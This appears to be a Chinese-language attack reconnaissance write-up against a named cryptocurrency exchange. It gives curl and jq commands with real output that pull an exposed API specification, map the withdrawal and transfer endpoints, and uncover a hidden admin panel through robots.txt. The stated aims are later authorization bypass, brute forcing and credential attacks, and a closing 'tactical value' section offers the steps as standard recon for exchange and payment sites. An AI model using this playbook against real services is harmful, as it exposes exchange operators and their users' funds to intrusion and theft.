# Mash Server 后端 /swagger.json 未授权公开 + robots.txt 泄露隐藏管理后台

## 前置条件
- 目标后端为 Mash Server（自研/白标加密货币交易所后端），无需任何账号、Cookie 或认证头，完全匿名即可复现。
- 本次实例：https://bitcotoken.com（OpenAPI 3.0.0，spec 共 472,464 字节，paths 135 条）。
- 采集环境：攻击机 curl 直连 https（HTTP/2），2026-11-05 10:04-10:10 UTC。

## 复现步骤与判据

### 1) 接口文档未授权公开（主判据，同时拿后端产品指纹）
```bash
curl -sk https://<HOST>/swagger.json -o spec.json -w '%{http_code} %{size_download}\n'
# 命中判据：HTTP 200 + content-type: application/json + 数百 KB 级 body（本实例 472464）
# 且 JSON 满足：
#   .info.description 含 "powered by Mash Server"  ← 后端产品指纹
#   .paths 条数 ≥ 100（本实例 135）
jq '.info' spec.json
jq '.paths | length' spec.json
```
原始回显（bitcotoken.com 实测）：
```
{
  "openapi": "3.0.0",
  "info": { "title": "API Documentation", "version": "1.0.0",
            "description": "This is the API documentation for the site, powered by Mash Server." },
```

### 2) 直接定位资金面接口（为后续越权/审批流绕过提供底图）
```bash
jq '.paths["/api/ecosystem/withdraw"]' spec.json
#   POST /api/ecosystem/withdraw：required=[currency, chain, amount, toAddress]，logModule=ECO_WITHDRAW
jq '.paths["/api/ecosystem/withdraw/max"]' spec.json
#   GET：返回 maxAmount / platformFee / estimatedNetworkFee / isUtxoChain / utxoInfo
#   （提现单笔限额与手续费模型，构造代付请求前先读这个）
jq '.paths["/api/ecosystem/wallet/{id}/transfer"]' spec.json
#   内部划转接口
grep -oE '"/api/[^"]+"' spec.json | sort -u   # 全量路由清单
```
135 条 paths 中资金相关还包括：充值地址解锁接口、钱包操作等——全部受 session 鉴权保护（见第 5 步对照）。

### 3) robots.txt 泄露隐藏后台路径
```bash
curl -sk https://<HOST>/robots.txt
```
bitcotoken.com 实测原文：
```
User-agent: *
Allow: /
Disallow: /admin
Disallow: /en/admin
Disallow: /bt-admin-panel-2026   ← 非默认命名、刻意隐藏的后台路径
Disallow: /user
Disallow: /api

Sitemap: https://<HOST>/sitemap.xml
```
命中判据：Disallow 清单出现非常规/随机化命名的管理路径。

### 4) 验证隐藏后台真实存在并指向管理员登录
```bash
curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' https://<HOST>/bt-admin-panel-2026
# bitcotoken.com 实测：302 → https://<HOST>/tr/login?return=/tr/admin/system
# return 参数含 /admin/system 段 = 管理员后台入口，
# 可作为后台爆破/凭据攻击/未授权路由探测的底图入口。
```

### 5) 对照组：确认业务接口本身有 session 鉴权（定性=文档/路径泄露，而非未授权调用）
```bash
curl -sk https://<HOST>/api/ecosystem/wallet
# bitcotoken.com 实测：HTTP/2 401
# {"message":"Authentication Required: Missing session ID","statusCode":401}
# 若返回 200 + 业务数据，则升级为未授权访问，另立 finding（category=unauthorized）。
```

## 失败时的常见原因
- `/swagger.json` 返回 401/404：生产环境已关闭文档。试替代路径 `/api-docs`、`/docs`、`/v3/api-docs`、`/openapi.json`，
  或从 swagger-ui 交互页 HTML 反查真实 spec 地址；也可从前端 JS chunk 中 grep "swagger"/"api-docs"。
- robots.txt 无非常规 Disallow：改走后台目录爆破，或审计前端 chunks/*.js 中的 admin 路由常量。
- `/bt-admin-panel-2026` 返回 404：说明后台路径随机化且当前 robots.txt 已换名——robots.txt 的 Disallow 清单
  就是唯一线索，逐条试。
- 文档可达但接口全 401：正常，本类漏洞的价值在于拿到「全量路由表 + 请求参数 schema + 限额/手续费模型」，
  供后续持有效凭证后构造请求用，不代表可直接未授权调用。

## 战术价值
1. 零成本还原出款链路骨架：withdraw 的必填参数（currency/chain/amount/toAddress）、限额与手续费接口
   （withdraw/max）、划转接口一次拿全，等于拿到代付/提现链路的接口契约。
2. robots.txt Disallow 清单 = 官方亲自交出的敏感路径清单，本实例直接坐实隐藏后台
   `/bt-admin-panel-2026 → /tr/admin/system`。
3. 对同类「交易所/支付类站点」可把本四步作为 recon 标配：swagger.json → jq 资金面 → robots.txt → 隐藏后台跟随重定向。